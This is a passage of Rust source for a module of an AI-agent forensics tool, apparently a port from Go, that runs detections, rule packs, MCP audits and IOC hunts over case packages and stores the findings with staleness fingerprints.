//! Package-level analysis: the one place a case package gets analyzed.
//!
//! Port of `.upstream/internal/analysis`. `run` executes the stages in
//! order — normalize (load the overlay), second witness (shell history and
//! endpoint logs), detections, rule packs, MCP audit, incident hunt,
//! supply chain, provenance, attack chains — and writes one consistent
//! set of results under `<pkg>/detections/`. The in-memory
//! `analyze_events` / `analyze_full` helpers in the crate root stay for
//! callers that already hold events.
//!
//! Rust ports of some Go helpers are stubs (`normalize::Status`,
//! `repro::Manifest`, `gaps::Input`, `lineage::Input`, `supplychain::Build`,
//! `mcpaudit::ScanPackage`, `provenance::Run`), so this module carries the
//! local input/manifest types the Go originals defined and uses the
//! available crate APIs directly.

use std::collections::{BTreeMap, HashSet};
use std::fs;
use std::path::{Path, PathBuf};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use agentdfir_casepkg::{self as casepkg, CaseInfo, Manifest};
use agentdfir_correlate::{
    self as correlate, EndpointOptions, EndpointResult, ExternalOptions, ShellHistoryAdapter,
};
use agentdfir_detect::{self as detect, builtin_rules, detect_events, Severity};
use agentdfir_endpoint::{self as endpoint, Format, Record};
use agentdfir_extinv::{self as extinv, ExternalInventory};
use agentdfir_fingerprint::fingerprint;
use agentdfir_gaps::{self as gaps, Gap};
use agentdfir_ioc::{self as ioc, ExtRef, Incident, Inputs, PkgRef, Verdict};
use agentdfir_lineage::{self as lineage, LineageGraph};
use agentdfir_mcpaudit::{self as mcpaudit, audit_servers, parse_mcp_config, McpServer};
use agentdfir_overlay as overlay;
use agentdfir_rulepack::{self as rulepack, Hit, Pack, PackSource};
use agentdfir_schema::{self as schema, Event, Finding};
use agentdfir_supplychain::{self as supplychain, Component, SupplyFinding};
use agentdfir_verify as verify;
use agentdfir_version::VERSION;
use serde::{Deserialize, Serialize};

pub const SIMULATED_MARKER: &str = ".agentdfir-simulated";
pub const RECEIPT_FORMAT: &str = "pipelock-receipt";
pub const COVERAGE_FILE: &str = "coverage.json";
pub const LINEAGE_FILE: &str = "lineage.json";
pub const SUPPLYCHAIN_FILE: &str = "supplychain.json";

/// Analyst-supplied inputs. Mirrors the Go `Options`.
pub type LogFn = Box<dyn FnMut(&str)>;

pub struct Options {
    pub endpoint_logs: Vec<PathBuf>,
    pub endpoint_format: Format,
    pub window: Duration,
    pub shell_history: Option<PathBuf>,
    pub gateway_log: Option<PathBuf>,
    pub gateway_map: Option<PathBuf>,
    pub gateway_servers: Vec<String>,
    pub rules_dir: Option<PathBuf>,
    pub no_builtin_packs: bool,
    pub honeytokens: Vec<String>,
    pub spawn_threshold: i64,
    pub known_dests: Vec<String>,
    pub ioc_files: Vec<PathBuf>,
    pub trust_keys: Option<PathBuf>,
    pub renormalize: bool,
    pub retire_excluded: bool,
    pub log: Option<LogFn>,
}

impl Default for Options {
    fn default() -> Self {
        Self {
            endpoint_logs: Vec::new(),
            endpoint_format: Format::Auto,
            window: Duration::ZERO,
            shell_history: None,
            gateway_log: None,
            gateway_map: None,
            gateway_servers: Vec::new(),
            rules_dir: None,
            no_builtin_packs: false,
            honeytokens: Vec::new(),
            spawn_threshold: 0,
            known_dests: Vec::new(),
            ioc_files: Vec::new(),
            trust_keys: None,
            renormalize: false,
            retire_excluded: false,
            log: None,
        }
    }
}

impl Options {
    fn logf(&mut self, msg: &str) {
        if let Some(log) = &mut self.log {
            log(msg);
        }
    }
}

/// Summary of one `run`. Mirrors the Go `Result`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct RunResult {
    pub events: usize,
    pub entities: usize,
    #[serde(default)]
    pub renormalized: bool,
    #[serde(default)]
    pub reused: usize,
    #[serde(default)]
    pub reparsed: usize,
    #[serde(default)]
    pub findings: Vec<Finding>,
    #[serde(default)]
    pub correlation: Option<EndpointResult>,
    #[serde(default)]
    pub mcp_servers: usize,
    #[serde(default)]
    pub provenance: usize,
    #[serde(default)]
    pub chains: usize,
    #[serde(default)]
    pub packs: Vec<PackSource>,
    #[serde(default)]
    pub witness: Option<agentdfir_witness::WitnessResult>,
    #[serde(default)]
    pub groups: usize,
    #[serde(default)]
    pub stage_notes: Vec<String>,
}

/// The part of `detections/analysis.json` staleness reads.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct Meta {
    #[serde(default)]
    pub events: usize,
    #[serde(default)]
    pub agentdfir_version: String,
    #[serde(default)]
    pub analysis_fingerprint: String,
    #[serde(default)]
    pub overlay_build: String,
    #[serde(default)]
    pub inputs_digest: String,
    #[serde(default)]
    pub options_digest: String,
    #[serde(default)]
    pub renormalized: bool,
    #[serde(default)]
    pub findings: usize,
    #[serde(default)]
    pub chains: usize,
    #[serde(default)]
    pub notes: Vec<String>,
    #[serde(default)]
    pub rule_packs: Vec<PackSource>,
    #[serde(default)]
    pub endpoint_logs: Vec<String>,
    #[serde(default)]
    pub gateway_log: String,
    #[serde(default)]
    pub rules_dir: String,
    #[serde(default)]
    pub honeytokens: usize,
    #[serde(default)]
    pub analyzed_utc: String,
}

fn analysis_fingerprint() -> String {
    fingerprint(format!("agentdfir-analysis\0{VERSION}").as_bytes())
}

fn parse_fingerprint() -> String {
    fingerprint(format!("agentdfir-parse\0{VERSION}").as_bytes())
}

/// Identify everything in the sealed zone analysis reads, by content
/// address, from the manifest's current records.
pub fn analysis_inputs(man: &Manifest) -> String {
    let mut keys: Vec<String> = man
        .current()
        .iter()
        .map(|a| {
            format!(
                "{}\0{}\0{}\0{}\0{}",
                a.status, a.logical_path, a.source_path, a.artifact_id, a.product
            )
        })
        .collect();
    keys.sort();
    let mut data = String::new();
    for k in &keys {
        data.push_str(k);
        data.push('\n');
    }
    fingerprint(data.as_bytes())
}

/// Identify the analyst-supplied inputs that change what a default
/// analysis would find.
pub fn options_digest(o: &Options) -> String {
    let mut data = format!(
        "rules={:?}\0nopacks={}\0spawn={}\0",
        o.rules_dir,
        o.no_builtin_packs,
        if o.spawn_threshold <= 0 {
            10
        } else {
            o.spawn_threshold
        }
    );
    for list in [&o.endpoint_logs, &o.ioc_files] {
        data.push_str(&format!("{list:?}\0"));
    }
    data.push_str(&format!(
        "{:?}\0{:?}\0{:?}\0",
        o.known_dests, o.honeytokens, o.gateway_servers
    ));
    data.push_str(&format!(
        "{:?}\0{:?}\0{:?}\0{:?}\0{}",
        o.shell_history,
        o.gateway_log,
        o.gateway_map,
        o.endpoint_format,
        o.window.as_millis()
    ));
    if let Some(t) = &o.trust_keys {
        data.push_str(&format!("\0trust={t:?}"));
    }
    fingerprint(data.as_bytes())
}

fn read_meta(pkg: &Path) -> Option<Meta> {
    let data = overlay::read_file(&pkg.join("detections").join("analysis.json")).ok()?;
    serde_json::from_slice(&data).ok()
}

/// Why the package's stored results must be recomputed, or `""` when
/// they are current.
pub fn stale_reason(pkg: &Path) -> String {
    if !overlay::exists(&pkg.join("detections").join("findings.json")) {
        return "no findings".into();
    }
    let Some(meta) = read_meta(pkg) else {
        return "no analysis metadata".into();
    };
    if meta.analysis_fingerprint.is_empty() {
        if !meta.agentdfir_version.is_empty() {
            return format!(
                "analysis was produced by agentdfir {}",
                meta.agentdfir_version
            );
        }
        return "analysis metadata carries no fingerprint".into();
    }
    if meta.analysis_fingerprint != analysis_fingerprint() {
        return format!(
            "analysis code changed since agentdfir {} produced these results",
            meta.agentdfir_version
        );
    }
    if let Ok(man) = casepkg::read_manifest(pkg) {
        if meta.inputs_digest != analysis_inputs(&man) {
            return "evidence changed since the last analysis".into();
        }
    }
    String::new()
}

/// Whether results need (re)computing.
pub fn stale(pkg: &Path) -> bool {
    !stale_reason(pkg).is_empty()
}

/// Whether the package's stored results are the ones `run` with these
/// options would produce now, and why not when they are not.
pub fn current(pkg: &Path, o: &Options) -> (bool, String) {
    if o.renormalize {
        return (false, "re-parse requested".into());
    }
    let why = stale_reason(pkg);
    if !why.is_empty() {
        return (false, why);
    }
    let Some(meta) = read_meta(pkg) else {
        return (
            false,
            "analysis options differ from the last analysis".into(),
        );
    };
    if meta.options_digest != options_digest(o) {
        return (
            false,
            "analysis options differ from the last analysis".into(),
        );
    }
    if o.retire_excluded {
        if let Ok(mut man) = casepkg::read_manifest(pkg) {
            if man.retire_excluded() > 0 {
                return (false, "artifacts to retire from the scan set".into());
            }
        }
    }
    (true, String::new())
}

/// Run a default analysis only when results are missing or stale.
pub fn ensure(pkg: &Path, log: Option<LogFn>) -> Result<Option<RunResult>, String> {
    let why = stale_reason(pkg);
    if why.is_empty() {
        return Ok(None);
    }
    let mut o = Options {
        log,
        ..Options::default()
    };
    if let Some(l) = &mut o.log {
        l(&format!(
            "Re-running analysis with agentdfir {VERSION}: {why}."
        ));
    }
    run(pkg, o).map(Some)
}

/// Load the overlay events.
pub fn load_events(pkg: &Path) -> Vec<Event> {
    overlay::read_jsonl(&pkg.join("normalized").join("events.jsonl"))
}

/// Load the overlay entities.
pub fn load_entities(pkg: &Path) -> Vec<schema::Entity> {
    overlay::read_jsonl(&pkg.join("normalized").join("entities.jsonl"))
}

/// How many events the last analysis of the package covered.
pub fn previous_events(pkg: &Path) -> usize {
    read_meta(pkg).map(|m| m.events).unwrap_or(0)
}

/// Load the persisted findings.
pub fn load_findings(pkg: &Path) -> Vec<Finding> {
    let Ok(data) = overlay::read_file(&pkg.join("detections").join("findings.json")) else {
        return Vec::new();
    };
    serde_json::from_slice(&data).unwrap_or_default()
}

/// Load the endpoint correlation summary analysis stored, or `None`.
pub fn load_correlation(pkg: &Path) -> Option<EndpointResult> {
    let Ok(data) = overlay::read_file(&pkg.join("detections").join("corroboration.json")) else {
        return None;
    };
    let v: serde_json::Value = serde_json::from_slice(&data).ok()?;
    let summary = v.get("summary")?;
    serde_json::from_value(summary.clone()).ok()
}

/// What coverage is computed from. Mirrors the Go `gaps.Input`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct GapsInput {
    #[serde(default)]
    pub events: Vec<Event>,
    #[serde(default)]
    pub findings: Vec<Finding>,
    #[serde(default)]
    pub correlation: Option<EndpointResult>,
    #[serde(default)]
    pub manifest: Option<Manifest>,
    #[serde(default)]
    pub case_id: String,
    #[serde(default)]
    pub host: String,
    #[serde(default)]
    pub case_info: Option<CaseInfo>,
    #[serde(default)]
    pub witness: Option<agentdfir_witness::WitnessResult>,
}

/// Assemble what coverage is computed from; `None` arguments load from
/// the overlay.
pub fn gaps_input(
    pkg: &Path,
    events: Option<Vec<Event>>,
    findings: Option<Vec<Finding>>,
    corr: Option<&EndpointResult>,
) -> GapsInput {
    let events = events.unwrap_or_else(|| load_events(pkg));
    let findings = findings.unwrap_or_else(|| load_findings(pkg));
    let mut in_ = GapsInput {
        events,
        findings,
        correlation: corr.cloned(),
        ..Default::default()
    };
    if let Ok(man) = casepkg::read_manifest(pkg) {
        in_.case_id = man.case_id.clone();
        in_.host = man.host.clone();
        in_.manifest = Some(man);
    }
    if let Ok(ci) = casepkg::read_case_info(pkg) {
        in_.case_info = Some(ci.clone());
        if in_.case_id.is_empty() {
            in_.case_id = ci.case_id;
        }
    }
    in_
}

/// What the lineage graph is built from. Mirrors the Go `lineage.Input`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct LineageInput {
    #[serde(default)]
    pub events: Vec<Event>,
    #[serde(default)]
    pub findings: Vec<Finding>,
    #[serde(default)]
    pub correlation: Option<EndpointResult>,
    #[serde(default)]
    pub case_id: String,
    /// Account key resolved from the first event's path/product.
    #[serde(default)]
    pub account: Option<String>,
}

/// Assemble what the lineage graph is built from.
pub fn lineage_input(
    pkg: &Path,
    events: Option<Vec<Event>>,
    findings: Option<Vec<Finding>>,
    corr: Option<&EndpointResult>,
) -> LineageInput {
    let events = events.unwrap_or_else(|| load_events(pkg));
    let findings = findings.unwrap_or_else(|| load_findings(pkg));
    let mut in_ = LineageInput {
        events,
        findings,
        correlation: corr.cloned(),
        ..Default::default()
    };
    if let Ok(man) = casepkg::read_manifest(pkg) {
        in_.case_id = man.case_id;
    }
    if let Some(ev) = in_.events.first() {
        let path = ev.source_logical_path.clone().unwrap_or_default();
        let product = ev.product.clone().unwrap_or_default();
        in_.account = Some(agentdfir_accounts::key_for_path(&path, &product));
    }
    in_
}

/// What the supply-chain report is built from. Mirrors the Go
/// `supplychain.Input`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct SupplyInput {
    #[serde(default)]
    pub events: Vec<Event>,
    #[serde(default)]
    pub findings: Vec<Finding>,
    #[serde(default)]
    pub correlation: Option<EndpointResult>,
    #[serde(default)]
    pub mcp: Option<McpInventory>,
    #[serde(default)]
    pub ext: Option<ExternalInventory>,
    #[serde(default)]
    pub case_id: String,
    #[serde(default)]
    pub host: String,
    #[serde(default)]
    pub rounds: usize,
}

/// MCP inventory scanned from a package.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct McpInventory {
    #[serde(default)]
    pub servers: Vec<McpServer>,
    #[serde(default)]
    pub configs: usize,
}

/// Assemble what the supply-chain report is built from; `None`
/// arguments load from the stored analysis.
pub fn supply_input(
    pkg: &Path,
    events: Option<Vec<Event>>,
    findings: Option<Vec<Finding>>,
    corr: Option<&EndpointResult>,
    mcp: Option<&McpInventory>,
    ext: Option<&ExternalInventory>,
) -> SupplyInput {
    let events = events.unwrap_or_else(|| load_events(pkg));
    let findings = findings.unwrap_or_else(|| load_findings(pkg));
    let correlation = corr.cloned().or_else(|| load_correlation(pkg));
    let mut in_ = SupplyInput {
        events,
        findings,
        correlation,
        mcp: mcp.cloned(),
        ext: ext.cloned(),
        ..Default::default()
    };
    if in_.mcp.is_none() {
        in_.mcp = Some(scan_mcp(pkg).0);
    }
    if in_.ext.is_none() {
        in_.ext = Some(scan_extensions(pkg));
    }
    if let Ok(man) = casepkg::read_manifest(pkg) {
        in_.case_id = man.case_id;
        in_.host = man.host;
    }
    if let Ok(ci) = casepkg::read_case_info(pkg) {
        in_.rounds = ci.rounds.len();
        if in_.case_id.is_empty() {
            in_.case_id = ci.case_id;
        }
    }
    in_
}

/// Coverage report written to `normalized/coverage.json`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct CoverageReport {
    #[serde(default)]
    pub schema: String,
    #[serde(default)]
    pub gaps: Vec<Gap>,
}

/// Read `normalized/coverage.json`, or `None` when missing/unreadable.
pub fn load_coverage(pkg: &Path) -> Option<CoverageReport> {
    let Ok(data) = overlay::read_file(&pkg.join("normalized").join(COVERAGE_FILE)) else {
        return None;
    };
    let r: CoverageReport = serde_json::from_slice(&data).ok()?;
    if r.schema != "coverage/v1" {
        return None;
    }
    Some(r)
}

/// Supply-chain report written to `normalized/supplychain.json`.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct SupplyReport {
    #[serde(default)]
    pub schema: String,
    #[serde(default)]
    pub components: Vec<Component>,
    #[serde(default)]
    pub findings: Vec<SupplyFinding>,
}

/// Read `normalized/supplychain.json`, or `None` when missing/unreadable.
pub fn load_supply_chain(pkg: &Path) -> Option<SupplyReport> {
    let Ok(data) = overlay::read_file(&pkg.join("normalized").join(SUPPLYCHAIN_FILE)) else {
        return None;
    };
    let r: SupplyReport = serde_json::from_slice(&data).ok()?;
    if r.schema != "supplychain/v1" {
        return None;
    }
    Some(r)
}

/// The collector rule naming a sealed external log of `format`.
pub fn external_log_rule(format: &str) -> String {
    format!("{}:{format}", casepkg::TYPE_EXTERNAL_LOG)
}

/// Whether a package was collected from a simulated profile.
pub fn is_simulated(man: &Manifest) -> bool {
    man.current().iter().any(|a| {
        let lp = a.logical_path.replace('\\', "/");
        let base = lp.rsplit('/').next().unwrap_or("");
        base == SIMULATED_MARKER
    })
}

/// Turn an extension inventory into hunt inputs.
pub fn ext_refs(inv: &ExternalInventory) -> Vec<ExtRef> {
    inv.items
        .iter()
        .filter(|item| !item.is_empty())
        .map(|item| ExtRef {
            id: item.clone(),
            version: String::new(),
            evidence: format!("{} (extension inventory)", inv.source),
            time: String::new(),
        })
        .collect()
}

/// Whether any incident carries an extension indicator.
pub fn wants_extensions(incs: &[Incident]) -> bool {
    incs.iter()
        .flat_map(|inc| &inc.indicators)
        .any(|ind| ind.kind == ioc::KIND_VSCODE_EXTENSION)
}

/// Selection for `hunt_case`. Mirrors the Go `HuntOptions`.
#[derive(Debug, Clone, Default)]
pub struct HuntOptions {
    pub incidents: Vec<String>,
    pub ioc_files: Vec<PathBuf>,
    pub raw_transcripts: bool,
    pub path: Option<PathBuf>,
    pub extensions: Option<ExternalInventory>,
    pub logs: bool,
    pub records: Vec<Record>,
    pub decoys: Vec<Incident>,
}

/// Run the incident IOC check over an analyzed package.
pub fn hunt_case(
    pkg: &Path,
    inv: Option<&McpInventory>,
    o: HuntOptions,
) -> Result<(Vec<Verdict>, Vec<String>), String> {
    let mut notes = Vec::new();
    let mut extra: Vec<Incident> = Vec::new();
    for f in &o.ioc_files {
        let (inc, skipped) =
            ioc::load_file(f).map_err(|e| format!("ioc feed {}: {e}", f.display()))?;
        if skipped > 0 {
            notes.push(format!(
                "ioc feed {}: {skipped} indicator(s) in unsupported forms were skipped",
                f.display()
            ));
        }
        extra.extend(inc);
    }
    let ids: Vec<&str> = o.incidents.iter().map(String::as_str).collect();
    let mut incs = ioc::for_selection(&extra, &ids).map_err(|e| e.to_string())?;
    incs.extend(o.decoys);
    let man = casepkg::read_manifest(pkg).map_err(|e| e.to_string())?;
    let inv = inv.cloned().unwrap_or_else(|| scan_mcp(pkg).0);
    let mut pkgs: Vec<PkgRef> = Vec::new();
    for s in &inv.servers {
        if s.command.is_empty() {
            continue;
        }
        let (name, version) = split_spec(&s.command);
        if name.is_empty() {
            continue;
        }
        pkgs.push(PkgRef {
            ecosystem: "npm".into(),
            name,
            version,
            evidence: format!("MCP server {}", s.name),
        });
    }
    let mut exts: Vec<ExtRef> = Vec::new();
    if wants_extensions(&incs) {
        let ei = o.extensions.clone().unwrap_or_else(|| scan_extensions(pkg));
        exts = ext_refs(&ei);
        if let Some(p) = &o.path {
            exts.extend(ext_refs(&extinv::inventory("home", Vec::new())));
            let _ = p;
        }
    }
    let mut in_ = Inputs {
        events: load_events(pkg).iter().map(to_event_input).collect(),
        packages: pkgs,
        extensions: exts,
        simulated: is_simulated(&man),
        raw_transcripts: o.raw_transcripts,
        path: o.path.clone(),
        ..Default::default()
    };
    if o.logs {
        in_.records = o
            .records
            .iter()
            .map(|r| ioc::LogRecord {
                time: r.time.clone(),
                kind: r.kind.clone(),
                source: r.source.clone(),
                ref_: r.ref_.clone(),
                cmdline: r.cmdline.clone(),
                exe: r.exe.clone(),
                parent_exe: r.parent_exe.clone(),
                url: r.url.clone(),
                dest_host: r.dest_host.clone(),
                dest_ip: r.dest_ip.clone(),
                source_ip: r.source_ip.clone(),
                file_path: r.file_path.clone(),
                ..Default::default()
            })
            .collect();
    }
    Ok((ioc::hunt(&incs, &in_), notes))
}

fn split_spec(spec: &str) -> (String, String) {
    let s = spec.to_ascii_lowercase();
    if let Some(i) = s.find("==") {
        if i > 0 {
            return (s[..i].to_string(), s[i + 2..].to_string());
        }
    }
    if let Some(rest) = s.strip_prefix('@') {
        if let Some(i) = rest.find('@') {
            return (s[..i + 1].to_string(), rest[i + 1..].to_string());
        }
        return (s, String::new());
    }
    if let Some(i) = s.find('@') {
        if i > 0 {
            return (s[..i].to_string(), s[i + 1..].to_string());
        }
    }
    (s, String::new())
}

fn to_event_input(e: &Event) -> ioc::EventInput {
    ioc::EventInput {
        event_type: e.event_type.clone(),
        tool: e.tool.clone().unwrap_or_default(),
        tool_call_id: e.tool_call_id.clone().unwrap_or_default(),
        command: e
            .command_full
            .clone()
            .or_else(|| e.command.clone())
            .unwrap_or_default(),
        file: e.file.clone().unwrap_or_default(),
        summary: e.summary.clone().unwrap_or_default(),
        ..Default::default()
    }
}

fn to_detect_event(e: &Event) -> detect::Event {
    detect::Event {
        id: e.event_id.clone(),
        event_type: e.event_type.clone(),
        tool: e.tool.clone().unwrap_or_default(),
        command: e.command.clone().unwrap_or_default(),
        command_full: e.command_full.clone().unwrap_or_default(),
        file: e.file.clone().unwrap_or_default(),
        text: e.summary.clone().unwrap_or_default(),
        summary: e.summary.clone().unwrap_or_default(),
        session_id: e.session_id.clone(),
        agent_id: e.agent_id.clone(),
        timestamp: e.timestamp.clone(),
        source_line: usize::try_from(e.source_line).unwrap_or(0),
        source_offset: e.source_offset,
        source_artifact: e.source_logical_path.clone().unwrap_or_default(),
        ..Default::default()
    }
}

fn severity_str(s: Severity) -> &'static str {
    match s {
        Severity::Info => "INFO",
        Severity::Low => "LOW",
        Severity::Medium => "MEDIUM",
        Severity::High => "HIGH",
        Severity::Critical => "CRITICAL",
    }
}

fn to_schema_finding(f: &detect::Finding) -> Finding {
    Finding {
        rule_id: f.rule_id.clone(),
        severity: severity_str(f.severity).into(),
        title: f.title.clone(),
        description: f.description.clone(),
        session_id: (!f.session_id.is_empty()).then(|| f.session_id.clone()),
        agent_id: (!f.agent_id.is_empty()).then(|| f.agent_id.clone()),
        evidence_refs: f.evidence_refs.clone(),
        related: f.related.clone(),
        status: if f.status.is_empty() {
            schema::STATE_UNKNOWN.into()
        } else {
            f.status.clone()
        },
        endpoint_corroboration: if f.endpoint.is_empty() {
            schema::STATE_UNKNOWN.into()
        } else {
            f.endpoint.clone()
        },
        mitre_atlas: f.mitre_atlas.clone(),
        mitre_attack: f.mitre_attack.clone(),
        confidence: (!f.confidence.is_empty()).then(|| f.confidence.clone()),
        confidence_reasons: f.reasons.clone(),
        timestamp: (!f.timestamp.is_empty()).then(|| f.timestamp.clone()),
        class: (!f.class.is_empty()).then(|| f.class.clone()),
        false_positive_notes: (!f.false_positive.is_empty()).then(|| f.false_positive.clone()),
        ..Default::default()
    }
}

fn to_rulepack_event(e: &Event) -> rulepack::Event {
    let mut fields: BTreeMap<String, Vec<String>> = BTreeMap::new();
    let put = |fields: &mut BTreeMap<String, Vec<String>>, k: &str, v: &str| {
        if !v.is_empty() {
            fields.entry(k.to_string()).or_default().push(v.to_string());
        }
    };
    let command = e
        .command_full
        .clone()
        .or_else(|| e.command.clone())
        .unwrap_or_default();
    put(&mut fields, "cmdline", &command);
    put(
        &mut fields,
        "file_path",
        &e.file.clone().unwrap_or_default(),
    );
    put(
        &mut fields,
        "dest_host",
        &e.network_destination.clone().unwrap_or_default(),
    );
    put(
        &mut fields,
        "time",
        &e.timestamp.clone().unwrap_or_default(),
    );
    put(&mut fields, "kind", &e.event_type);
    put(
        &mut fields,
        "source",
        &e.source_logical_path.clone().unwrap_or_default(),
    );
    put(&mut fields, "ref", &e.event_id);
    put(&mut fields, "user", &e.user.clone().unwrap_or_default());
    put(&mut fields, "host", &e.host.clone().unwrap_or_default());
    rulepack::Event {
        id: e.event_id.clone(),
        time: e.timestamp.clone().unwrap_or_default(),
        source: e.source_logical_path.clone().unwrap_or_default(),
        kind: e.event_type.clone(),
        fields,
        command,
        summary: e.summary.clone().unwrap_or_default(),
        ..Default::default()
    }
}

fn hit_to_finding(h: &Hit) -> Finding {
    Finding {
        rule_id: h.rule_id.clone(),
        severity: h.severity.clone(),
        title: h.title.clone(),
        description: h.description.clone(),
        evidence_refs: (!h.evidence.is_empty())
            .then(|| h.evidence.clone())
            .into_iter()
            .collect(),
        status: schema::STATE_UNKNOWN.into(),
        endpoint_corroboration: schema::STATE_UNKNOWN.into(),
        mitre_atlas: h.mitre_atlas.clone(),
        mitre_attack: h.mitre_attack.clone(),
        false_positive_notes: (!h.false_positive.is_empty()).then(|| h.false_positive.clone()),
        ..Default::default()
    }
}

fn mcp_finding_to_schema(f: &mcpaudit::McpFinding) -> Finding {
    Finding {
        rule_id: "MCP_AUDIT".into(),
        severity: f.severity.clone(),
        title: format!("{}: {}", f.server, f.issue),
        description: f.issue.clone(),
        status: schema::STATE_UNKNOWN.into(),
        endpoint_corroboration: schema::STATE_UNKNOWN.into(),
        ..Default::default()
    }
}

fn supply_finding_to_schema(f: &SupplyFinding) -> Finding {
    Finding {
        rule_id: "SUPPLY_CHAIN".into(),
        severity: f.severity.clone(),
        title: format!("{}: {}", f.component, f.issue),
        description: f.issue.clone(),
        status: schema::STATE_UNKNOWN.into(),
        endpoint_corroboration: schema::STATE_UNKNOWN.into(),
        ..Default::default()
    }
}

fn chain_finding_to_schema(f: &agentdfir_chain::ChainFinding) -> Finding {
    Finding {
        rule_id: f.chain_id.clone(),
        severity: f.severity.clone(),
        title: f.title.clone(),
        description: f.description.clone(),
        evidence_refs: f.event_ids.clone(),
        status: schema::STATE_UNKNOWN.into(),
        endpoint_corroboration: schema::STATE_UNKNOWN.into(),
        mitre_atlas: f.mitre_atlas.clone(),
        mitre_attack: f.mitre_attack.clone(),
        link_reason: (!f.link_reason.is_empty()).then(|| f.link_reason.clone()),
        ..Default::default()
    }
}

fn ioc_finding_to_schema(f: &ioc::Finding) -> Finding {
    Finding {
        rule_id: f.rule_id.clone(),
        severity: f.severity.clone(),
        title: f.title.clone(),
        description: f.description.clone(),
        evidence_refs: f.evidence_refs.clone(),
        related: f.related.clone(),
        status: f.status.clone(),
        endpoint_corroboration: f.endpoint.clone(),
        mitre_atlas: f.mitre_atlas.clone(),
        mitre_attack: f.mitre_attack.clone(),
        false_positive_notes: (!f.false_positive.is_empty()).then(|| f.false_positive.clone()),
        ..Default::default()
    }
}

fn to_verify_finding(f: &Finding) -> verify::Finding {
    verify::Finding {
        rule_id: f.rule_id.clone(),
        severity: f.severity.clone(),
        title: f.title.clone(),
        description: f.description.clone(),
        session_id: f.session_id.clone().unwrap_or_default(),
        agent_id: f.agent_id.clone().unwrap_or_default(),
        parent_agent_id: f.parent_agent_id.clone().unwrap_or_default(),
        related: f.related.clone(),
        evidence_refs: f.evidence_refs.clone(),
        status: f.status.clone(),
        endpoint: f.endpoint_corroboration.clone(),
        mitre_atlas: f.mitre_atlas.clone().unwrap_or_default(),
        mitre_attack: f.mitre_attack.clone().unwrap_or_default(),
        confidence: f.confidence.clone().unwrap_or_default(),
        reasons: f.confidence_reasons.clone(),
        timestamp: f.timestamp.clone().unwrap_or_default(),
        class: f.class.clone().unwrap_or_default(),
        false_positive_notes: f.false_positive_notes.clone().unwrap_or_default(),
        chain_steps: f
            .chain_steps
            .iter()
            .map(|s| verify::ChainStep {
                step: s.step.clone(),
                event_id: s.event_id.clone(),
                timestamp: s.timestamp.clone().unwrap_or_default(),
                agent_id: s.agent_id.clone().unwrap_or_default(),
                summary: s.summary.clone().unwrap_or_default(),
                evidence: s.evidence.clone(),
                link: s.link.clone().unwrap_or_default(),
            })
            .collect(),
        link_reason: f.link_reason.clone().unwrap_or_default(),
        proof_grade: f.proof_grade.clone().unwrap_or_default(),
        source_kind: f.source_kind.clone().unwrap_or_default(),
        execution_state: f.execution_state.clone().unwrap_or_default(),
        impact_state: f.impact_state.clone().unwrap_or_default(),
        source_completeness: f.source_completeness.clone().unwrap_or_default(),
    }
}

fn from_verify_finding(f: &verify::Finding) -> Finding {
    Finding {
        rule_id: f.rule_id.clone(),
        severity: f.severity.clone(),
        title: f.title.clone(),
        description: f.description.clone(),
        session_id: (!f.session_id.is_empty()).then(|| f.session_id.clone()),
        agent_id: (!f.agent_id.is_empty()).then(|| f.agent_id.clone()),
        parent_agent_id: (!f.parent_agent_id.is_empty()).then(|| f.parent_agent_id.clone()),
        related: f.related.clone(),
        evidence_refs: f.evidence_refs.clone(),
        status: f.status.clone(),
        endpoint_corroboration: f.endpoint.clone(),
        mitre_atlas: (!f.mitre_atlas.is_empty()).then(|| f.mitre_atlas.clone()),
        mitre_attack: (!f.mitre_attack.is_empty()).then(|| f.mitre_attack.clone()),
        confidence: (!f.confidence.is_empty()).then(|| f.confidence.clone()),
        confidence_reasons: f.reasons.clone(),
        timestamp: (!f.timestamp.is_empty()).then(|| f.timestamp.clone()),
        class: (!f.class.is_empty()).then(|| f.class.clone()),
        false_positive_notes: (!f.false_positive_notes.is_empty())
            .then(|| f.false_positive_notes.clone()),
        chain_steps: f
            .chain_steps
            .iter()
            .map(|s| schema::ChainStep {
                step: s.step.clone(),
                event_id: s.event_id.clone(),
                timestamp: (!s.timestamp.is_empty()).then(|| s.timestamp.clone()),
                agent_id: (!s.agent_id.is_empty()).then(|| s.agent_id.clone()),
                summary: (!s.summary.is_empty()).then(|| s.summary.clone()),
                evidence: s.evidence.clone(),
                link: (!s.link.is_empty()).then(|| s.link.clone()),
            })
            .collect(),
        link_reason: (!f.link_reason.is_empty()).then(|| f.link_reason.clone()),
        proof_grade: (!f.proof_grade.is_empty()).then(|| f.proof_grade.clone()),
        source_kind: (!f.source_kind.is_empty()).then(|| f.source_kind.clone()),
        execution_state: (!f.execution_state.is_empty()).then(|| f.execution_state.clone()),
        impact_state: (!f.impact_state.is_empty()).then(|| f.impact_state.clone()),
        source_completeness: (!f.source_completeness.is_empty())
            .then(|| f.source_completeness.clone()),
        ..Default::default()
    }
}

fn dedupe(findings: Vec<Finding>) -> Vec<Finding> {
    let mut seen: HashSet<String> = HashSet::new();
    let mut out = Vec::new();
    for f in findings {
        let key = format!(
            "{}|{}|{}|{}|{}",
            f.rule_id,
            f.session_id.clone().unwrap_or_default(),
            f.agent_id.clone().unwrap_or_default(),
            f.evidence_refs.join("|"),
            f.title
        );
        if seen.insert(key) {
            out.push(f);
        }
    }
    out
}

fn sev_rank(s: &str) -> i32 {
    match s {
        "CRITICAL" => 5,
        "HIGH" => 4,
        "MEDIUM" => 3,
        "LOW" => 2,
        "INFO" => 1,
        _ => 0,
    }
}

fn sort_by_severity(findings: &mut [Finding]) {
    findings.sort_by_key(|f| std::cmp::Reverse(sev_rank(&f.severity)));
}

/// Walk `pkg` (bounded depth) for MCP config files and audit them.
fn scan_mcp(pkg: &Path) -> (McpInventory, Vec<mcpaudit::McpFinding>) {
    let mut servers: Vec<McpServer> = Vec::new();
